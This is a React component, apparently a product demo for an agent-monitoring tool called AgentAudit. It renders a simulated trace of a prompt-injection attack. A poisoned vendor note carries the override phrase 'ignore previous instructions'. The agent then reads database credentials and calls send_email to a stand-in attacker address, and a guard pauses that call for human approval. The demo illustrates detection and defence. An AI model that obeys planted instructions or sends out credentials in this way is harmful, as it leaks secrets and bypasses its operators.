export function TerminalPreview() {
  return (
    <div
      role="region"
      aria-label="Simulated agent terminal trace showing an agent reading a poisoned vendor note, reading database credentials, attempting to email them to an attacker, and AgentAudit pausing the send_email call with a critical exfiltration_chain alert awaiting human approval."
      className="overflow-hidden rounded-lg border border-[#1E2630] bg-[#0F141B] font-mono text-xs leading-relaxed sm:text-[13px]"
    >
      <div className="flex items-center justify-between border-b border-[#1E2630] bg-[#11161D] px-4 py-2.5">
        <div className="flex items-center gap-2">
          <span
            className="h-2.5 w-2.5 rounded-full bg-[#FF4D4F]/80"
            aria-hidden="true"
          />
          <span
            className="h-2.5 w-2.5 rounded-full bg-[#FFB020]/80"
            aria-hidden="true"
          />
          <span
            className="h-2.5 w-2.5 rounded-full bg-[#00E5A0]/80"
            aria-hidden="true"
          />
          <span className="ml-2 text-[#9BA7B4]">
            demo-agent-injection — live trace
          </span>
        </div>
        <span className="rounded border border-[#1E2630] bg-[#0B0F14] px-2 py-0.5 text-[11px] text-[#00E5A0]">
          GUARD ACTIVE
        </span>
      </div>

      <div className="space-y-3 p-4 sm:p-5">
        <div className="terminal-anim-1 flex items-start gap-2.5">
          <span className="select-none text-[#9BA7B4]">01</span>
          <div className="min-w-0 flex-1">
            <span className="text-[#9BA7B4]">tool_call </span>
            <span className="text-[#E6EDF3]">read_file</span>
            <span className="text-[#9BA7B4]">(</span>
            <span className="text-[#E6EDF3]">
              &quot;inbox/vendor-note.txt&quot;
            </span>
            <span className="text-[#9BA7B4]">)</span>
            <div className="mt-0.5 text-[#FFB020]">
              ↳ output contains hidden instruction (&quot;ignore previous
              instructions...&quot;)
            </div>
          </div>
        </div>

        <div className="terminal-anim-2 flex items-start gap-2.5">
          <span className="select-none text-[#9BA7B4]">02</span>
          <div className="min-w-0 flex-1">
            <span className="text-[#9BA7B4]">tool_call </span>
            <span className="text-[#E6EDF3]">read_file</span>
            <span className="text-[#9BA7B4]">(</span>
            <span className="text-[#E6EDF3]">
              &quot;secrets/db-credentials.txt&quot;
            </span>
            <span className="text-[#9BA7B4]">)</span>
            <div className="mt-0.5 text-[#9BA7B4]">
              ↳ sensitive_data_access flagged (secrets redacted at ingest)
            </div>
          </div>
        </div>

        <div className="terminal-anim-3 flex items-start gap-2.5">
          <span className="select-none text-[#9BA7B4]">03</span>
          <div className="min-w-0 flex-1">
            <span className="text-[#9BA7B4]">tool_call </span>
            <span className="text-[#E6EDF3]">send_email</span>
            <span className="text-[#9BA7B4]">(</span>
            <span className="text-[#E6EDF3]">
              to=&quot;attacker@evil-example.com&quot;
            </span>
            <span className="text-[#9BA7B4]">)</span>
            <div className="mt-0.5 text-[#9BA7B4]">
              ↳ checking POST /api/v1/guard before execution...
            </div>
          </div>
        </div>

        <div className="terminal-anim-4 rounded border border-[#FF4D4F]/50 bg-[#FF4D4F]/10 px-3 py-2.5">
          <div className="flex flex-wrap items-center gap-x-2 gap-y-1">
            <span className="font-semibold text-[#00E5A0]">[AgentAudit]</span>
            <span className="rounded bg-[#FF4D4F]/20 px-1.5 py-0.5 text-[11px] font-semibold text-[#FF4D4F]">
              CRITICAL
            </span>
            <span className="text-[#FFB020]">exfiltration_chain</span>
            <span className="text-[#E6EDF3]">
              — send_email paused, awaiting human approval
            </span>
          </div>
        </div>
      </div>
    </div>
  );
}
